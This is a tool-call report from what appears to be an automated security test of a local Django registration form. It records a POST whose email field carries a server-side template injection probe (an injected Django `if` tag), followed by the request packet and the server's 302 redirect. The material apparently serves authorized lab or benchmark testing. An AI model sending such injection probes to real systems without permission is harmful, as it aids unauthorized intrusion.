# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: post_step2_email_ssti_probe
- **Call ID**: 3IfH3EnzsBor8D2qMTxd33UwSKf

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: sessionid=hs1symk6ecvkeex30opaaydkgw5dp2i7; csrftoken=ubwdLV9X7DTbgFtN88JEXD7PQ10ncb8F
    Referer: http://127.0.0.1:32795/accounts/register/step2/
https: auto
method: POST
post-params: csrfmiddlewaretoken=bOU5I7ekMxGM0TstCxwyUDxyiBJUJJcZvPg8jSd7J0pN6oL6Av52H6udYsz7LKau&email=test{%+if+1%3D%3D1+%7DEMAIL_SSTI{%+endif+{%7D}@example.com
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step2/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step2/)
[info] request packet (600 bytes):
POST /accounts/register/step2/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: sessionid=hs1symk6ecvkeex30opaaydkgw5dp2i7; csrftoken=ubwdLV9X7DTbgFtN88JEXD7PQ10ncb8F
Referer: http://127.0.0.1:32795/accounts/register/step2/
Content-Length: 181

csrfmiddlewaretoken=bOU5I7ekMxGM0TstCxwyUDxyiBJUJJcZvPg8jSd7J0pN6oL6Av52H6udYsz7LKau&email=test%7B%25%2Bif%2B1%253D%253D1%2B%257DEMAIL_SSTI%7B%25%2Bendif%2B%7B%257D%7D%40example.com
[info] remote 127.0.0.1:32795 is open
[info] dns: 110ns, connect: 191.215µs, server: 22.917364ms, total: 23.804713ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:600] saved to /home/djx/yakit-projects/temp/http-request-2937027681.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-1108060915.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 03:55:02 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step3/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=hs1symk6ecvkeex30opaaydkgw5dp2i7; expires=Thu, 03 Dec 2026 03:55:02 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
